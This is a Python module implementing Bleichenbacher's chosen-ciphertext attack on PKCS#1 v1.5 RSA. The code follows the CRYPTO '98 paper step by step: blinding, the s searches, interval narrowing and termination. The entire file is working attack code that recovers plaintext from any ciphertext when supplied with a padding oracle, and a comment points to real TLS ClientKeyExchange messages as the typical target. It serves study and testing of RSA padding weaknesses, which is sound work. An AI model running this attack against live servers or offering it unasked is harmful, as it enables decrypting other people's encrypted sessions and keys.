"""Bleichenbacher's chosen-ciphertext attack against PKCS#1 v1.5 RSA.

Reference:
    Daniel Bleichenbacher, "Chosen Ciphertext Attacks Against Protocols
    Based on the RSA Encryption Standard PKCS #1", CRYPTO '98.

The implementation follows the paper's notation exactly:

    B   = 2^(8(k-2))                — the value where 0x00 0x02 begins
    [2B, 3B - 1]                    — the conforming-plaintext interval
    M   = list of [a, b] sub-ranges still possible for m
    s   = current multiplier such that O(c·s^e mod N) is true
    M'  = M narrowed using s

The four steps below correspond to §3 of the paper:

    Step 1 (blinding) — only run when c is not itself conforming.
    Step 2a (first search) — find the smallest s ≥ ceil(N / 3B) for which
                              c·s^e mod N is conforming.
    Step 2b (multiple-interval search) — increment s until conforming.
    Step 2c (single-interval narrow search) — bracket s using the current
                              [a, b] and an `r` value derived from it.
    Step 3 (narrow M) — replace each old interval with the conforming
                              sub-intervals reachable through s.
    Step 4 (terminate) — when M = {[a, a]}, return a.
"""

from __future__ import annotations

from typing import Callable, List, Tuple

Interval = Tuple[int, int]
Oracle = Callable[[int], bool]


def attack(
    c: int,
    n: int,
    e: int,
    oracle: Oracle,
    progress: Callable[[int, int, int], None] | None = None,
) -> int:
    """Recover plaintext m from ciphertext c using a PKCS#1 v1.5 padding oracle.

    Args:
        c:       target ciphertext as an integer (0 <= c < n).
        n:       RSA modulus.
        e:       RSA public exponent.
        oracle:  callable c' -> True iff (c'^d mod n) starts with 0x00 0x02.
        progress: optional callback(iteration, num_intervals, log2_remaining).

    Returns:
        The recovered plaintext m as an integer (0 <= m < n).
    """
    k = (n.bit_length() + 7) // 8
    big_b = 1 << (8 * (k - 2))
    big_b2 = 2 * big_b
    big_b3 = 3 * big_b

    # Step 1: blinding. Skipped when c is already conforming, which is the
    # usual TLS case (we're attacking a real ClientKeyExchange that the
    # client built correctly).
    if oracle(c):
        s0 = 1
        c0 = c
    else:
        s0 = 2
        while not oracle((c * pow(s0, e, n)) % n):
            s0 += 1
        c0 = (c * pow(s0, e, n)) % n

    intervals: List[Interval] = [(big_b2, big_b3 - 1)]
    s = (n + big_b3 - 1) // big_b3  # Step 2a starting point: ceil(n / 3B).
    iteration = 0

    while True:
        iteration += 1

        if iteration == 1 or len(intervals) > 1:
            # Step 2a (first iteration) or Step 2b: linear search from s upward.
            if iteration == 1:
                s_candidate = s
            else:
                s_candidate = s + 1
            while not oracle((c0 * pow(s_candidate, e, n)) % n):
                s_candidate += 1
            s = s_candidate
        else:
            # Step 2c: single-interval search using r and the bound on s.
            a, b = intervals[0]
            r = (2 * (b * s - big_b2) + n - 1) // n  # ceil(2(bs - 2B) / n)
            found = False
            while not found:
                s_lo = (big_b2 + r * n + b - 1) // b  # ceil((2B + rn) / b)
                s_hi = (big_b3 + r * n) // a          # floor((3B + rn) / a)
                for s_candidate in range(s_lo, s_hi + 1):
                    if oracle((c0 * pow(s_candidate, e, n)) % n):
                        s = s_candidate
                        found = True
                        break
                if not found:
                    r += 1

        # Step 3: narrow each interval using s.
        new_intervals: List[Interval] = []
        for a, b in intervals:
            r_lo = (a * s - big_b3 + 1 + n - 1) // n  # ceil((as - 3B + 1) / n)
            r_hi = (b * s - big_b2) // n              # floor((bs - 2B) / n)
            for r in range(r_lo, r_hi + 1):
                a_new = max(a, (big_b2 + r * n + s - 1) // s)
                b_new = min(b, (big_b3 - 1 + r * n) // s)
                if a_new <= b_new:
                    _merge_interval(new_intervals, (a_new, b_new))
        if not new_intervals:
            raise RuntimeError(
                "interval set went empty — oracle is inconsistent or arithmetic is off"
            )
        intervals = new_intervals

        if progress is not None:
            remaining = sum(b - a + 1 for a, b in intervals)
            progress(iteration, len(intervals), remaining.bit_length())

        # Step 4: termination.
        if len(intervals) == 1 and intervals[0][0] == intervals[0][1]:
            m_blinded = intervals[0][0]
            return (m_blinded * pow(s0, -1, n)) % n


def _merge_interval(intervals: List[Interval], new: Interval) -> None:
    """Insert `new` into `intervals`, merging any overlap with existing entries.

    The interval set in M can stay small in practice (often 1–3 entries)
    because successive narrowings usually collapse overlaps. This helper
    keeps the list canonical so Step 4's termination check is meaningful.
    """
    a, b = new
    merged: List[Interval] = []
    for x, y in intervals:
        if y < a - 1 or x > b + 1:
            merged.append((x, y))
        else:
            a = min(a, x)
            b = max(b, y)
    merged.append((a, b))
    intervals.clear()
    intervals.extend(merged)
